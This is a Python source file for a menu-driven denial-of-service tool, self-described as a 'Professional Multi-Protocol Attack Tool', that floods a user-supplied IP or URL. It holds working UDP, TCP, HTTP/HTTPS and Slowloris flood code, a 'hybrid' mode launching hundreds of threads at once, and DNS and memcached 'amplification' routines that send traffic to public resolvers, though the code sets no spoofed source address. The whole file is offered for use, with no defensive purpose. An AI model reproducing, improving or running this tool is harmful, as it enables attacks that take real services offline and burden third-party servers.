#!/usr/bin/env python3
"""
1781 DDoS ENGINE v5.2 - WINDOWS FIXED
Professional Multi-Protocol Attack Tool
"""

import socket
import random
import threading
import time
import sys
import os
import struct
import hashlib
from urllib.parse import urlparse

# ============ CONFIGURATION ============
MAX_THREADS = 5000
PACKET_SIZE = 65507

# ============ SIMPLE SPOOFING ============
def random_ip():
    return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,255)}"

def random_port():
    return random.randint(1024, 65535)

def random_user_agent():
    agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Linux; Android 11) AppleWebKit/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15"
    ]
    return random.choice(agents)

# ============ LAYER 4 ATTACKS ============
class Layer4Attacks:
    
    @staticmethod
    def udp_flood(target_ip, target_port, size=1400):
        """UDP flood - bandwidth saturation"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1048576)
        payload = os.urandom(size)
        
        while True:
            try:
                sock.sendto(payload, (target_ip, target_port))
                sock.sendto(payload, (target_ip, target_port + random.randint(1, 10)))
            except:
                sock.close()
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    @staticmethod
    def tcp_flood(target_ip, target_port):
        """TCP connection flood"""
        def attack():
            while True:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(2)
                    sock.connect((target_ip, target_port))
                    sock.send(b"GET / HTTP/1.1\r\n" + os.urandom(1024) + b"\r\n\r\n")
                    sock.close()
                except:
                    pass
        
        for _ in range(100):
            threading.Thread(target=attack, daemon=True).start()

# ============ LAYER 7 ATTACKS ============
class Layer7Attacks:
    
    @staticmethod
    def http_flood(target_url, threads=1000):
        """HTTP/HTTPS flood with SSL support"""
        parsed = urlparse(target_url)
        host = parsed.hostname
        path = parsed.path or "/"
        port = 443 if parsed.scheme == "https" else 80
        use_ssl = parsed.scheme == "https"
        
        def attack():
            while True:
                try:
                    if use_ssl:
                        import ssl
                        context = ssl.create_default_context()
                        context.check_hostname = False
                        context.verify_mode = ssl.CERT_NONE
                        sock = context.wrap_socket(socket.socket(), server_hostname=host)
                    else:
                        sock = socket.socket()
                    
                    sock.connect((host, port))
                    random_path = f"{path}?{random.randint(1,999999)}"
                    request = (
                        f"GET {random_path} HTTP/1.1\r\n"
                        f"Host: {host}\r\n"
                        f"User-Agent: {random_user_agent()}\r\n"
                        f"Accept: */*\r\n"
                        f"Connection: keep-alive\r\n"
                        f"\r\n"
                    )
                    for _ in range(100):
                        sock.send(request.encode())
                    sock.close()
                except:
                    pass
        
        for _ in range(threads):
            threading.Thread(target=attack, daemon=True).start()
        print(f"[HTTP] Flooding {target_url} with {threads} threads")
    
    @staticmethod
    def slowloris(target_ip, target_port=80):
        """Slowloris - keep connections open"""
        sockets_list = []
        
        for _ in range(500):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(4)
                sock.connect((target_ip, target_port))
                sock.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\nHost: {target_ip}\r\n".encode())
                sockets_list.append(sock)
            except:
                pass
        
        while True:
            for sock in sockets_list[:]:
                try:
                    sock.send(f"X-{random.randint(0, 5000)}: {random.randint(1, 5000)}\r\n".encode())
                except:
                    sockets_list.remove(sock)
            time.sleep(random.randint(5, 15))

# ============ AMPLIFICATION ATTACKS ============
class AmplificationAttacks:
    
    @staticmethod
    def dns_amplification(target_ip):
        """DNS amplification attack"""
        payload = b'\x00\x00\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x07example\x03com\x00\x00\x01\x00\x01' + b'\x00' * 40
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        dns_servers = ["8.8.8.8", "8.8.4.4", "1.1.1.1", "9.9.9.9"]
        
        while True:
            for server in dns_servers:
                try:
                    sock.sendto(payload, (server, 53))
                    sock.sendto(payload, (target_ip, 53))
                except:
                    pass
            time.sleep(0.01)
    
    @staticmethod
    def memcached_amplification(target_ip):
        """Memcached amplification"""
        payload = b'\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n' * 20
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        
        while True:
            try:
                sock.sendto(payload, (target_ip, 11211))
            except:
                pass

# ============ HYBRID ATTACK ENGINE ============
class HybridNuker:
    
    def __init__(self, target_ip, target_port, target_url=None):
        self.ip = target_ip
        self.port = target_port
        self.url = target_url
        self.running = True
    
    def start_all(self):
        """Launch all attack vectors"""
        print(f"\n[HYBRID] Target: {self.ip}:{self.port}")
        print("[HYBRID] Launching attack vectors...\n")
        
        # UDP Flood - 500 threads
        for _ in range(500):
            t = threading.Thread(target=Layer4Attacks.udp_flood, args=(self.ip, self.port, 1400))
            t.daemon = True
            t.start()
        
        # TCP Flood - 200 threads
        for _ in range(200):
            t = threading.Thread(target=Layer4Attacks.tcp_flood, args=(self.ip, self.port))
            t.daemon = True
            t.start()
        
        # Slowloris - 1 thread (handles 500+ sockets)
        t = threading.Thread(target=Layer7Attacks.slowloris, args=(self.ip, self.port))
        t.daemon = True
        t.start()
        
        # DNS Amplification
        t = threading.Thread(target=AmplificationAttacks.dns_amplification, args=(self.ip,))
        t.daemon = True
        t.start()
        
        # Memcached Amplification
        t = threading.Thread(target=AmplificationAttacks.memcached_amplification, args=(self.ip,))
        t.daemon = True
        t.start()
        
        # HTTP Flood if URL provided
        if self.url:
            t = threading.Thread(target=Layer7Attacks.http_flood, args=(self.url, 1000))
            t.daemon = True
            t.start()
        
        print("[✓] All attacks launched successfully!")
        print("[!] Press Ctrl+C to stop\n")
        
        try:
            while self.running:
                time.sleep(30)
                print(f"[STATUS] Attack ongoing - {self.ip}:{self.port}")
        except KeyboardInterrupt:
            self.running = False
            print("\n[!] Attack stopped")

# ============ MAIN MENU ============
def main():
    # Windows compatibility - no geteuid on Windows
    if os.name == 'nt':
        print("[!] Running on Windows - UDP/TCP attacks will work")
    else:
        if hasattr(os, 'geteuid') and os.geteuid() != 0:
            print("[!] Warning: Run as root for maximum effectiveness\n")
    
    while True:
        os.system("cls" if os.name == "nt" else "clear")
        
        print("""
    ╔══════════════════════════════════════════════════════╗
    ║         1781  |  DDoS ENGINE v5.2 - WINDOWS FIXED     ║
    ║         Professional Multi-Protocol Attack Tool      ║
    ╚══════════════════════════════════════════════════════╝
    
    [1] Full Hybrid Attack (UDP + TCP + Slowloris + Amplification)
    [2] UDP Flood Only
    [3] TCP Flood Only  
    [4] HTTP/HTTPS Flood Only
    [5] Slowloris Attack
    [6] Exit
        """)
        
        choice = input("[?] Select attack mode (1-6): ").strip()
        
        if choice == "1":
            ip = input("[?] Target IP: ").strip()
            port = int(input("[?] Target Port: ") or "80")
            url = input("[?] Target URL (optional, press enter to skip): ").strip()
            
            if not url:
                url = None
            
            print("\n[!] Starting FULL HYBRID ATTACK...")
            time.sleep(1)
            nuker = HybridNuker(ip, port, url)
            nuker.start_all()
        
        elif choice == "2":
            ip = input("[?] Target IP: ").strip()
            port = int(input("[?] Target Port: ") or "80")
            threads = int(input("[?] Threads (100-2000): ") or "500")
            
            print(f"\n[!] Launching UDP flood with {threads} threads...")
            for _ in range(threads):
                threading.Thread(target=Layer4Attacks.udp_flood, args=(ip, port, 1400), daemon=True).start()
            
            try:
                while True:
                    time.sleep(30)
                    print(f"[STATUS] UDP flooding {ip}:{port}")
            except KeyboardInterrupt:
                print("\n[!] Stopped")
        
        elif choice == "3":
            ip = input("[?] Target IP: ").strip()
            port = int(input("[?] Target Port: ") or "80")
            
            print(f"\n[!] Launching TCP flood...")
            Layer4Attacks.tcp_flood(ip, port)
            
            try:
                while True:
                    time.sleep(30)
                    print(f"[STATUS] TCP flooding {ip}:{port}")
            except KeyboardInterrupt:
                print("\n[!] Stopped")
        
        elif choice == "4":
            url = input("[?] Target URL (http:// or https://): ").strip()
            threads = int(input("[?] Threads (100-2000): ") or "1000")
            
            if not url.startswith(("http://", "https://")):
                url = "http://" + url
            
            Layer7Attacks.http_flood(url, threads)
            
            try:
                while True:
                    time.sleep(30)
                    print(f"[STATUS] HTTP flooding {url}")
            except KeyboardInterrupt:
                print("\n[!] Stopped")
        
        elif choice == "5":
            ip = input("[?] Target IP: ").strip()
            port = int(input("[?] Target Port: ") or "80")
            
            print(f"\n[!] Launching Slowloris on {ip}:{port}...")
            Layer7Attacks.slowloris(ip, port)
        
        elif choice == "6":
            print("[*] Exiting...")
            sys.exit(0)
        
        else:
            print("[!] Invalid choice")
            time.sleep(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Exited by user")
        sys.exit(0)
    except Exception as e:
        print(f"[!] Error: {e}")
        input("Press Enter to exit...")